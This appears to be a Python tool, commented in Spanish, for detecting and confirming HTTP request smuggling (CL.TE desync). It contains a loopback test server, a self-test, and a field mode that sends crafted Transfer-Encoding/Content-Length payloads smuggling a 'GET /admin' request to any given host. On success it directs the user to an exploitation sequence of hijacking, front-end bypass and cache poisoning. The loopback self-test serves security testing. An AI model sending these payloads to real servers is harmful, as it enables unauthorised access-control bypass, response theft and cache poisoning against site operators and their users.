#!/usr/bin/env python3
"""smuggle_probe.py — banco de desync HTTP en loopback (certifica KB-SMUGGLE-01 P1+P2).

Levanta un ORIGEN de pruebas con framing configurable y le lanza la secuencia
de sondas de `resources/recipes/KB-SMUGGLE-01.md`:

  modo `te`  el origen honra Transfer-Encoding aunque venga Content-Length
             → superficie CL.TE clásica (el desync nace del desacuerdo)
  modo `cl`  el origen honra Content-Length e ignora TE → control negativo

Sondas certificadas en loopback:
  P2 (oráculo de contenido, el definitivo)
      POST con TE+CL que cubre exactamente el terminator + `GET /admin`
      smugglado + tu propio `GET /`. Si entre las respuestas recibidas hay
      una de /admin ANTES de la respuesta a tu petición propia → desync
      confirmado POR CONTENIDO (fila [B] ligadura de R39).
  P1 (timing, abre la puerta — nunca juzga solo)
      Mismo POST pero el body del GET smugglado nunca llega: el origen se
      queda esperando y la conexión queda muda hasta el deadline.
      Señal de timing; el veredicto lo da P2 (gotcha #1 de la receta).

Control negativo R39: la MISMA carga contra modo `cl` produce 2 respuestas
sin robo — si el modo `te` también lo diera, el oráculo estaría roto.

Uso:
  python -B smuggle_probe.py --self-test             # fixture loopback determinista
  python -B smuggle_probe.py --probe TARGET[:PORT]   # modo campo (best-effort)

Portable: solo stdlib (socket/threading/time). Cero dependencias, cero red
foránea en el self-test (todo 127.0.0.1).
Códigos: 0 ejecutado · 2 fail-closed (--probe sin conexión).
"""
from __future__ import annotations

import argparse
import socket
import sys
import threading
import time

UA = "smuggle-probe/1.0 (trazer portable)"
BODY_DEADLINE = 30.0  # el servidor loopback espera generoso; el cliente manda


# --------------------------------------------------------------------------
# Reader buffered con deadline sobre un socket
# --------------------------------------------------------------------------
class _Stream:
    def __init__(self, con: socket.socket):
        self.con = con
        self.buf = b""

    def _fill(self, deadline: float) -> str:
        self.con.settimeout(max(0.005, deadline - time.monotonic()))
        try:
            chunk = self.con.recv(65536)
        except (socket.timeout, TimeoutError):
            return "timeout"
        except OSError:
            return "eof"
        if not chunk:
            return "eof"
        self.buf += chunk
        return "ok"

    def read_until(self, sep: bytes, deadline: float) -> bytes | None:
        """Lee hasta `sep` (inclusive). None solo si hay timeout; EOF devuelve
        lo parcial (puede ser b"" si el otro extremo cerró limpio)."""
        while True:
            i = self.buf.find(sep)
            if i >= 0:
                out = self.buf[: i + len(sep)]
                self.buf = self.buf[i + len(sep):]
                return out
            r = self._fill(deadline)
            if r == "timeout":
                return None
            if r == "eof":
                out, self.buf = self.buf, b""
                return out

    def read_exact(self, n: int, deadline: float) -> bytes | None:
        while len(self.buf) < n:
            r = self._fill(deadline)
            if r == "timeout":
                return None
            if r == "eof":
                out, self.buf = self.buf, b""
                return out
        out = self.buf[:n]
        self.buf = self.buf[n:]
        return out


def _parse_headers(block: bytes) -> tuple[str, dict[str, str]]:
    lines = block.split(b"\r\n")
    req_line = lines[0].decode("latin-1", "replace")
    headers: dict[str, str] = {}
    for ln in lines[1:]:
        if b":" in ln:
            k, v = ln.split(b":", 1)
            headers[k.decode("latin-1").strip().lower()] = v.decode("latin-1").strip()
    return req_line, headers


# --------------------------------------------------------------------------
# Origen loopback con framing configurable
# --------------------------------------------------------------------------
def _read_chunked_body(st: _Stream, deadline: float) -> None:
    while True:
        ln = st.read_until(b"\r\n", deadline)
        if ln is None:
            return
        try:
            size = int(ln.strip(), 16)
        except ValueError:
            return
        if size == 0:
            st.read_until(b"\r\n", deadline)  # CRLF final del terminator
            return
        if st.read_exact(size, deadline) is None:
            return
        st.read_until(b"\r\n", deadline)


def run_server(mode: str, host: str, port: int, seen: list) -> socket.socket:
    """Acepta conexiones keep-alive (una por conexión, en bucle) y las sirve
    con el framing de `mode`. `seen` recoje (request_line, path) de cada
    petición completa parseada (append atómico, seguro entre hilos)."""
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, port))
    srv.listen(8)

    def serve_conn(con: socket.socket) -> None:
        st = _Stream(con)
        deadline = time.monotonic() + BODY_DEADLINE
        while True:
            block = st.read_until(b"\r\n\r\n", deadline)
            if block is None or b"\r\n\r\n" not in block:
                break
            req_line, headers = _parse_headers(block)
            if not req_line or " " not in req_line:
                break
            te = headers.get("transfer-encoding", "").lower()
            cl = headers.get("content-length")
            if "chunked" in te and mode == "te":
                _read_chunked_body(st, deadline)          # TE gana sobre CL
            elif cl is not None:
                st.read_exact(int(cl), deadline)          # CL gana (modo cl)
            elif "chunked" in te:
                _read_chunked_body(st, deadline)          # fallback sin CL
            # sin CL ni TE → body vacío (regla HTTP válida)
            path = req_line.split(" ")[1]
            seen.append((req_line, path))
            body = f"BODY:{path}".encode()
            try:
                con.sendall(
                    b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n"
                    b"Content-Length: " + str(len(body)).encode() + b"\r\n"
                    b"Connection: keep-alive\r\n\r\n" + body
                )
            except OSError:
                break
        try:
            con.close()
        except OSError:
            pass

    def serve() -> None:
        while True:
            try:
                con, _addr = srv.accept()
            except OSError:
                return
            threading.Thread(target=serve_conn, args=(con,), daemon=True).start()

    th = threading.Thread(target=serve, daemon=True)
    th.start()
    return srv


# --------------------------------------------------------------------------
# Cliente sonda: carga única, lectura de respuestas hasta deadline
# --------------------------------------------------------------------------
def _read_response(st: _Stream, deadline: float) -> tuple[str, str] | None:
    line = st.read_until(b"\r\n", deadline)
    if line is None or not line.strip():
        return None
    status = line.decode("latin-1", "replace").strip()
    headers: dict[str, str] = {}
    while True:
        hl = st.read_until(b"\r\n", deadline)
        if hl is None or hl in (b"\r\n", b""):
            break
        if b":" in hl:
            k, v = hl.split(b":", 1)
            headers[k.decode("latin-1").strip().lower()] = v.decode("latin-1").strip()
    n = int(headers.get("content-length", "0") or 0)
    body = st.read_exact(n, deadline) if n else b""
    return status, (body or b"").decode("latin-1", "replace")


def probe_to(host: str, port: int, payload: bytes, deadline_s: float) -> dict:
    con = socket.create_connection((host, port), timeout=max(1.0, deadline_s))
    con.settimeout(max(0.05, deadline_s))
    con.sendall(payload)
    st = _Stream(con)
    end = time.monotonic() + deadline_s
    responses: list[tuple[str, str]] = []
    while time.monotonic() < end:
        r = _read_response(st, end)
        if r is None:
            break
        responses.append(r)
    deadline_hit = not responses or time.monotonic() >= end - 0.05
    try:
        con.close()
    except OSError:
        pass
    return {"responses": responses, "deadline_hit": deadline_hit}


# --------------------------------------------------------------------------
# Cargas de sonda (literales de la receta, host parametrizado)
# --------------------------------------------------------------------------
def p2_payload(host: str) -> bytes:
    """POST TE+CL con el terminator cubierto + GET /admin smugglado + GET propio."""
    smuggled = f"GET /admin HTTP/1.1\r\nHost: {host}\r\n\r\n"
    own = f"GET / HTTP/1.1\r\nHost: {host}\r\n\r\n"
    cl = 5 + len(smuggled.encode())  # "0\r\n\r\n" + headers del GET smugglado
    head = (
        f"POST / HTTP/1.1\r\nHost: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {cl}\r\nTransfer-Encoding: chunked\r\n\r\n"
    )
    return (head + "0\r\n\r\n" + smuggled + own).encode()


def p1_payload(host: str) -> bytes:
    """Mismo POST pero el GET smugglado anuncia CL:10 y su body NUNCA llega."""
    smuggled = f"GET /admin HTTP/1.1\r\nHost: {host}\r\nContent-Length: 10\r\n\r\n"
    cl = 5 + len(smuggled.encode())
    head = (
        f"POST / HTTP/1.1\r\nHost: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {cl}\r\nTransfer-Encoding: chunked\r\n\r\n"
    )
    return (head + "0\r\n\r\n" + smuggled).encode()


def own_get(host: str) -> bytes:
    return f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode()


# --------------------------------------------------------------------------
# Self-test determinista en loopback
# --------------------------------------------------------------------------
def _free_port() -> int:
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


def self_test() -> int:
    failures: list[str] = []

    def check(name: str, cond: bool, detail: str = "") -> None:
        if cond:
            print(f"  [ok] {name}")
        else:
            print(f"  [FAIL] {name} {detail}")
            failures.append(name)

    # ── A · P2 robo de respuesta contra origen TE ─────────────────────────
    seen: list = []
    port = _free_port()
    srv = run_server("te", "127.0.0.1", port, seen)
    try:
        r = probe_to("127.0.0.1", port, p2_payload("127.0.0.1"), 1.5)
        bodies = [b for _, b in r["responses"]]
        check("P2/te: 3 respuestas", len(r["responses"]) == 3,
              f"got={len(r['responses'])} bodies={bodies}")
        check("P2/te: /admin robada antes de la propia",
              len(bodies) == 3 and "/admin" in bodies[1] and bodies[2] == "BODY:/",
              f"bodies={bodies}")
        check("P2/te: el origen vio 3 peticiones (POST + smuggled + propia)",
              [p for _, p in seen] == ["/", "/admin", "/"], f"seen={seen}")
    finally:
        srv.close()

    # ── B · Control negativo R39: misma carga contra origen CL ────────────
    seen2: list = []
    port2 = _free_port()
    srv2 = run_server("cl", "127.0.0.1", port2, seen2)
    try:
        r2 = probe_to("127.0.0.1", port2, p2_payload("127.0.0.1"), 1.5)
        bodies2 = [b for _, b in r2["responses"]]
        check("P2/cl: 2 respuestas (el CL se come el smuggled)",
              len(r2["responses"]) == 2, f"got={len(r2['responses'])} bodies={bodies2}")
        check("P2/cl: sin /admin en ninguna respuesta",
              not any("/admin" in b for b in bodies2), f"bodies={bodies2}")
    finally:
        srv2.close()

    # ── C · P1 timing: el origen espera body que nunca llega ──────────────
    seen3: list = []
    port3 = _free_port()
    srv3 = run_server("te", "127.0.0.1", port3, seen3)
    try:
        t0 = time.monotonic()
        r3 = probe_to("127.0.0.1", port3, p1_payload("127.0.0.1"), 1.5)
        elapsed = time.monotonic() - t0
        check("P1/te: una respuesta (la del POST) y luego silencio",
              len(r3["responses"]) == 1, f"got={len(r3['responses'])}")
        check("P1/te: deadline alcanzado (muda ≥ 1.4s)",
              r3["deadline_hit"] and elapsed >= 1.4, f"elapsed={elapsed:.2f}s")
        check("P1/te: el origen procesó la 1ª petición y nada más",
              len(seen3) >= 1 and seen3[0][1] == "/", f"seen={seen3}")
    finally:
        srv3.close()

    # ── D · fail-closed: --probe sin servidor ─────────────────────────────
    closed = _free_port()
    try:
        rc = main(["--probe", f"127.0.0.1:{closed}", "--deadline", "0.5"])
        check("fail-closed: puerto muerto → rc=2", rc == 2, f"rc={rc}")
    except SystemExit as e:
        check("fail-closed: puerto muerto → rc=2", e.code == 2, f"rc={e.code}")

    if failures:
        print(f"SELF-TEST FAIL: {len(failures)} — {', '.join(failures)}")
        return 1
    print("SELF-TEST PASS: P2 robo confirmado por contenido (3 respuestas, /admin robada)"
          " + control negativo CL limpio (2 respuestas) + P1 timing mudo ≥deadline"
          " + fail-closed rc=2")
    return 0


# --------------------------------------------------------------------------
# Modo campo: tabla sonda | señal | veredicto
# --------------------------------------------------------------------------
def field_probe(host: str, port: int, deadline_s: float) -> int:
    # Baseline: qué responde el origen a tu GET / limpio (conn propia).
    base = probe_to(host, port, own_get(host), deadline_s)
    baseline = base["responses"][0][1] if base["responses"] else ""

    # P1 timing.
    p1 = probe_to(host, port, p1_payload(host), deadline_s)
    n1 = len(p1["responses"])
    if n1 == 1 and p1["deadline_hit"]:
        s1 = f"1 respuesta y luego silencio hasta el deadline"
        v1 = "timing: el origen se quedó esperando body (abre la puerta, no juzga)"
    elif n1 >= 2:
        s1 = f"{n1} respuestas antes del deadline"
        v1 = "timing limpio: nada quedó atrapado — probar P2 igualmente"
    else:
        s1 = "0 respuestas"
        v1 = "INCONCLUSIVE: sin señal de timing"

    # P2 oráculo de contenido.
    p2 = probe_to(host, port, p2_payload(host), deadline_s)
    bodies = [b for _, b in p2["responses"]]
    n2 = len(bodies)
    if n2 >= 3 and bodies[1] != baseline:
        s2 = f"{n2} respuestas; la 2ª no coincide con el baseline"
        v2 = "CL.TE CONFIRMADO por contenido (robo de respuesta)"
    elif n2 == 2 and bodies[1] == baseline and baseline:
        s2 = "2 respuestas; la tuya coincide con el baseline"
        v2 = "control negativo: sin desync por esta vía"
    else:
        s2 = f"{n2} respuestas (baseline {'vacío' if not baseline else 'ok'})"
        v2 = "INCONCLUSIVE: medir con Burp Repeater (curl normaliza TE)"

    print(f"PROBE {host}:{port} — {UA}")
    print(f"{'sonda':<12} | {'señal':<52} | veredicto")
    print(f"{'baseline':<12} | GET / limpio → {len(baseline)} bytes{' (vacío!)' if not baseline else ''} | referencia del oráculo")
    print(f"{'P1 timing':<12} | {s1:<52} | {v1}")
    print(f"{'P2 stealing':<12} | {s2:<52} | {v2}")
    if "CONFIRMADO" in v2:
        print("\nSiguiente: secuencia de explotación de KB-SMUGGLE-01"
              " (secuestro → bypass frontal → veneno de caché → queue poisoning).")
        print("P3-P7 (superficie H2) siguen pendientes de campo: curl normaliza TE.")
    return 0


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(prog="smuggle_probe.py", description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--self-test", action="store_true",
                   help="fixture loopback determinista (P2 robo + control CL + P1 timing)")
    g.add_argument("--probe", metavar="HOST[:PORT]",
                   help="modo campo contra el target (puerto 80 por defecto)")
    ap.add_argument("--deadline", type=float, default=3.0,
                    help="deadline de lectura por sonda en segundos (defecto 3.0)")
    args = ap.parse_args(argv)

    if args.self_test:
        return self_test()

    target = args.probe
    host, port = target, 80
    if ":" in target.rsplit("]", 1)[-1]:
        host, _, p = target.rpartition(":")
        port = int(p)
    try:
        socket.create_connection((host, port), timeout=max(1.0, args.deadline)).close()
    except OSError as exc:
        print(f"[smuggle_probe] FAIL-CLOSED: {host}:{port} sin conexión ({exc})",
              file=sys.stderr)
        return 2
    return field_probe(host, port, args.deadline)


if __name__ == "__main__":
    sys.exit(main())
